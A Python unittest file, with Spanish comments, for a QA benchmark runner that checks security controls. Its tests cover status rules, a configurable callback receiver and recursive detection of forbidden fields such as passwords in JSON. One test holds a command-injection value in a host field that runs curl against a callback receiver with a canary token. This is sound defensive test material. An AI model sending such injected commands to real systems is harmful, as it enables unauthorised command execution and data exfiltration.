"""
================================================================================
 PRUEBAS DE LAS CORRECCIONES DE REVISIÓN (MÓDULO 6)
================================================================================
 Cubre las tres correcciones derivadas de la revisión de código:
 1. Regla de estado anti-falsos-positivos (_decide_status): errores parciales
    nunca se reportan como CONTROL_EFECTIVO.
 2. Dirección de callback del receptor configurable (fix Docker Compose): el
    payload L4 no queda clavado a 127.0.0.1.
 3. Búsqueda RECURSIVA de patrones prohibidos en JSON anidado.
================================================================================
"""

import os
import unittest

from qa_agent.benchmarks.schema import (
    QAPassCriteria,
    STATUS_CONTROL_EFECTIVO,
    STATUS_CONTROL_FALLIDO,
    STATUS_ERROR,
)
from qa_agent.benchmarks.evaluator import BenchmarkRunner


class TestStatusDecisionRule(unittest.TestCase):
    """Regla de estado: un error parcial jamás es CONTROL_EFECTIVO."""

    def test_defect_found_is_failed(self):
        self.assertEqual(
            BenchmarkRunner._decide_status(defect_found=True, probe_error=False),
            STATUS_CONTROL_FALLIDO,
        )

    def test_defect_takes_priority_over_error(self):
        self.assertEqual(
            BenchmarkRunner._decide_status(defect_found=True, probe_error=True),
            STATUS_CONTROL_FALLIDO,
        )

    def test_error_without_defect_is_error_not_effective(self):
        # El caso clave de la revisión: sonda con error de red y sin defecto
        # NO debe reportarse como efectivo.
        self.assertEqual(
            BenchmarkRunner._decide_status(defect_found=False, probe_error=True),
            STATUS_ERROR,
        )

    def test_clean_run_is_effective(self):
        self.assertEqual(
            BenchmarkRunner._decide_status(defect_found=False, probe_error=False),
            STATUS_CONTROL_EFECTIVO,
        )


class TestReceiverCallbackConfigurable(unittest.TestCase):
    """La dirección de callback del receptor debe ser configurable."""

    def test_explicit_callback_url(self):
        runner = BenchmarkRunner(receiver_callback_url="http://receiver:8888")
        self.assertEqual(runner.receiver_callback_url, "http://receiver:8888")

    def test_env_var_callback_url(self):
        os.environ["QA_RECEIVER_CALLBACK_URL"] = "http://receiver-compose:9999"
        try:
            runner = BenchmarkRunner()
            self.assertEqual(
                runner.receiver_callback_url, "http://receiver-compose:9999"
            )
        finally:
            del os.environ["QA_RECEIVER_CALLBACK_URL"]

    def test_default_falls_back_to_receiver_url(self):
        runner = BenchmarkRunner(receiver_url="http://127.0.0.1:8888")
        self.assertEqual(runner.receiver_callback_url, "http://127.0.0.1:8888")

    def test_callback_placeholder_substituted_in_payload(self):
        runner = BenchmarkRunner(receiver_callback_url="http://receiver:8888")
        data = {"host": "127.0.0.1; curl {receiver_callback}/log?t={canary_token}"}
        res = runner._replace_canary_recursive(data, "audit_xyz")
        self.assertEqual(
            res["host"], "127.0.0.1; curl http://receiver:8888/log?t=audit_xyz"
        )
        self.assertNotIn("{receiver_callback}", res["host"])


class TestRecursiveForbiddenSearch(unittest.TestCase):
    """Búsqueda recursiva de patrones prohibidos en JSON anidado."""

    def test_detects_nested_sensitive_field(self):
        crit = QAPassCriteria(forbidden_content_patterns=["password", "hash"])
        payload = {"user": {"name": "jdoe", "extra": {"password": "Summer2024!"}}}
        found = crit.find_forbidden(payload)
        self.assertIn("password", found)

    def test_detects_in_list_of_objects(self):
        crit = QAPassCriteria(forbidden_content_patterns=["card_number"])
        payload = {"items": [{"id": 1}, {"payment": {"card_number": "4111..."}}]}
        self.assertIn("card_number", crit.find_forbidden(payload))

    def test_clean_payload_returns_empty(self):
        crit = QAPassCriteria(forbidden_content_patterns=["password"])
        payload = {"user": {"name": "jdoe", "role": "admin"}}
        self.assertEqual(crit.find_forbidden(payload), [])

    def test_plain_text_still_works(self):
        crit = QAPassCriteria(forbidden_content_patterns=["SqlException"])
        self.assertIn("SqlException", crit.find_forbidden("System.Data.SqlException: ..."))

    def test_no_patterns_returns_empty(self):
        crit = QAPassCriteria(forbidden_content_patterns=[])
        self.assertEqual(crit.find_forbidden({"password": "x"}), [])


class TestL4ReceiverDownIsError(unittest.TestCase):
    """Si el receptor c2 no es accesible, L4 debe ser ERROR, no EFECTIVO."""

    def test_receiver_unreachable_marks_error(self):
        # Receptor apuntando a un puerto muerto -> callback lanza -> ERROR.
        runner = BenchmarkRunner(
            base_url="http://localhost:8080",
            receiver_url="http://127.0.0.1:59999",
        )

        def _boom(_token):
            raise ConnectionError("receptor caído")

        runner._canary_callback_received = _boom  # type: ignore

        # Sonda sintética que requiere canario y no detecta otro defecto.
        from qa_agent.benchmarks.schema import TestCaseDef
        case = TestCaseDef.from_dict({
            "id": "TC-TEST-L4", "name": "L4 synthetic", "validation_level": 4,
            "endpoint": "/noop", "rule_to_verify": "x",
            "qa_pass_criteria": {"forbidden_canary_callback": True},
            "probes": [{"probe_id": "p", "requires_canary": True}],
        })

        def _fake_send(_endpoint, _probe, _token):
            return 200, ""  # respuesta válida, sin patrones ni status prohibido

        runner._send_probe = _fake_send  # type: ignore
        res = runner._run_case(case)
        self.assertEqual(res.overall_status, STATUS_ERROR)


if __name__ == "__main__":
    unittest.main()
